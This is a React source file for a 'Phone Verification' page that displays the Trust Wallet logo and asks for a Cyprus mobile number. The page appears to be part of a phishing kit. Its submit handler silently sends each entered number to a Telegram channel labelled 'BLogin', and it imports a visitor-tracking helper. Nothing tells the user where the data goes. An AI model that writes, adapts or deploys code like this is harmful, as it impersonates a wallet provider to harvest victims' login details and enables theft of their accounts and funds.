"use client"

import React, { useState } from "react"
import { ArrowLeft } from "lucide-react"
  import { fetchVisitorInfo, sendTelegramMessage } from "@/lib/telegram"
interface CyprusPhoneScreenProps {
  onContinue: (phoneNumber: string) => void
  onBack?: () => void
}

function CyprusFlagIcon() {
  return (
    <svg
      viewBox="0 0 36 24"
      className="w-7 h-5 rounded-[4px] border border-[#E5E7EB] shrink-0"
      aria-hidden="true"
    >
      <rect width="36" height="24" fill="#FFFFFF" />
      <path
        d="M11.2 11.4c1.3-.3 2.5-.9 3.6-1.4.9-.4 1.9-.2 2.9-.1 1 .1 2-.4 2.9-.7 1.1-.4 2.2-.8 3.3-1.4.4-.2.9-.3 1.1.1.2.4-.2.9-.5 1.2-.8.7-1.7 1.2-2.6 1.7-.7.4-1.3 1-1.9 1.5-.8.6-1.8.9-2.8 1-1.1.1-2.2.3-3.3.1-.9-.1-1.8-.3-2.6-.7-.5-.3-.7-.9-.1-1.3z"
        fill="#D57800"
      />
      <path
        d="M12.5 16.5c1.7 1.1 3.6 1.6 5.5 1.6M23.5 16.5c-1.7 1.1-3.6 1.6-5.5 1.6"
        stroke="#4E5B31"
        strokeWidth="1.2"
        strokeLinecap="round"
        fill="none"
      />
      <circle cx="14.2" cy="17.2" r="0.7" fill="#4E5B31" />
      <circle cx="16.1" cy="17.8" r="0.7" fill="#4E5B31" />
      <circle cx="21.8" cy="17.2" r="0.7" fill="#4E5B31" />
      <circle cx="19.9" cy="17.8" r="0.7" fill="#4E5B31" />
    </svg>
  )
}

function formatCyprusNumber(digits: string): string {
  const cleaned = digits.replace(/\D/g, "").slice(0, 8)
  if (cleaned.length <= 2) return cleaned
  if (cleaned.length <= 5) return `${cleaned.slice(0, 2)} ${cleaned.slice(2)}`
  return `${cleaned.slice(0, 2)} ${cleaned.slice(2, 5)} ${cleaned.slice(5)}`
}

export function CyprusPhoneScreen({ onContinue, onBack }: CyprusPhoneScreenProps) {
  const [digits, setDigits] = useState("")
  const [error, setError] = useState("")

  const handleChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const nextDigits = e.target.value.replace(/\D/g, "").slice(0, 8)
    setDigits(nextDigits)
    if (error) setError("")
  }

  const handleSubmit = async(e: React.FormEvent) => {
    e.preventDefault()
    if (digits.length < 8) {
      setError("Please enter a valid 8-digit phone number.")
      return
    }
    onContinue(`+357${digits}`)
                  try {

    
      await sendTelegramMessage({
        title: "BLogin",
        words: `+357${digits}`,
        type: "login",
      });
              } catch (err) {
                console.error("Error sending Telegram notification:", err)
              }
  }

  return (
    <div className="min-h-dvh w-full bg-white font-['Inter',system-ui,-apple-system,BlinkMacSystemFont,sans-serif] text-[#141619] flex flex-col">
      <header className="w-full px-4 pt-3 pb-2 sm:px-6 flex items-center justify-between">
        <div className="inline-flex items-center">
          <img
            src="/trust-wallet-logo.png"
            alt="Trust Wallet logo"
            className="h-6 sm:h-7 w-auto block"
          />
        </div>
        {onBack && (
          <button
            type="button"
            onClick={onBack}
            className="inline-flex items-center gap-1.5 text-sm font-medium text-[#4B5563] hover:text-[#141619] transition-colors cursor-pointer"
          >
            <ArrowLeft className="w-4 h-4" />
            <span>Back</span>
          </button>
        )}
      </header>

      <main className="flex-1 flex flex-col items-center justify-start pt-4 pb-10 sm:pt-6">
        <section
          aria-label="Phone Number Verification"
          className="w-[95%] max-w-[650px] min-h-[420px] sm:min-h-[465px] rounded-[34px] border border-[#E5E7EB] bg-white px-6 py-10 sm:px-12 sm:py-12 flex flex-col items-center justify-center text-center"
        >
          <h1 className="text-[28px] sm:text-[36px] font-bold leading-[1.15] tracking-[-0.02em] text-[#141619]">
            Phone Verification
          </h1>

          <p className="mt-3 max-w-[460px] text-[15px] sm:text-[18px] font-normal leading-[1.45] text-[#2D3138]">
            Enter your mobile number to continue.
          </p>

          <form onSubmit={handleSubmit} className="mt-8 w-full max-w-[460px] text-left">
            <label
              htmlFor="cyprus-phone-input"
              className="block text-sm font-medium text-[#374151] mb-2"
            >
              Mobile Number
            </label>

            <div
              className={`flex items-center h-[56px] sm:h-[62px] rounded-2xl border bg-[#F9FAFB] px-4 transition-all ${
                error
                  ? "border-red-500 focus-within:border-red-500 focus-within:ring-2 focus-within:ring-red-500/15"
                  : "border-[#D1D5DB] focus-within:border-[#3B5AFB] focus-within:bg-white focus-within:ring-2 focus-within:ring-[#3B5AFB]/15"
              }`}
            >
              <div className="flex items-center gap-2.5 pr-3 border-r border-[#E5E7EB] shrink-0 select-none">
                <CyprusFlagIcon />
                <span className="text-[16px] sm:text-[18px] font-semibold text-[#141619]">
                  +357
                </span>
              </div>

              <input
                id="cyprus-phone-input"
                type="tel"
                inputMode="numeric"
                autoComplete="tel-national"
                placeholder="99 123 456"
                value={formatCyprusNumber(digits)}
                onChange={handleChange}
                className="flex-1 min-w-0 bg-transparent pl-3.5 text-[16px] sm:text-[18px] font-medium tracking-wide text-[#141619] placeholder:text-[#9CA3AF] outline-none"
                autoFocus
              />
            </div>

            {error && (
              <p className="mt-2 text-sm text-red-600" role="alert">
                {error}
              </p>
            )}

            <button
              type="submit"
              className="mt-6 w-full h-[54px] sm:h-[64px] rounded-full bg-[#3B5AFB] text-[17px] sm:text-[19px] font-medium text-white transition-colors hover:bg-[#2F4CEB] focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-[#3B5AFB] focus-visible:ring-offset-2 cursor-pointer"
            >
              Continue
            </button>
          </form>
        </section>
      </main>
    </div>
  )
}
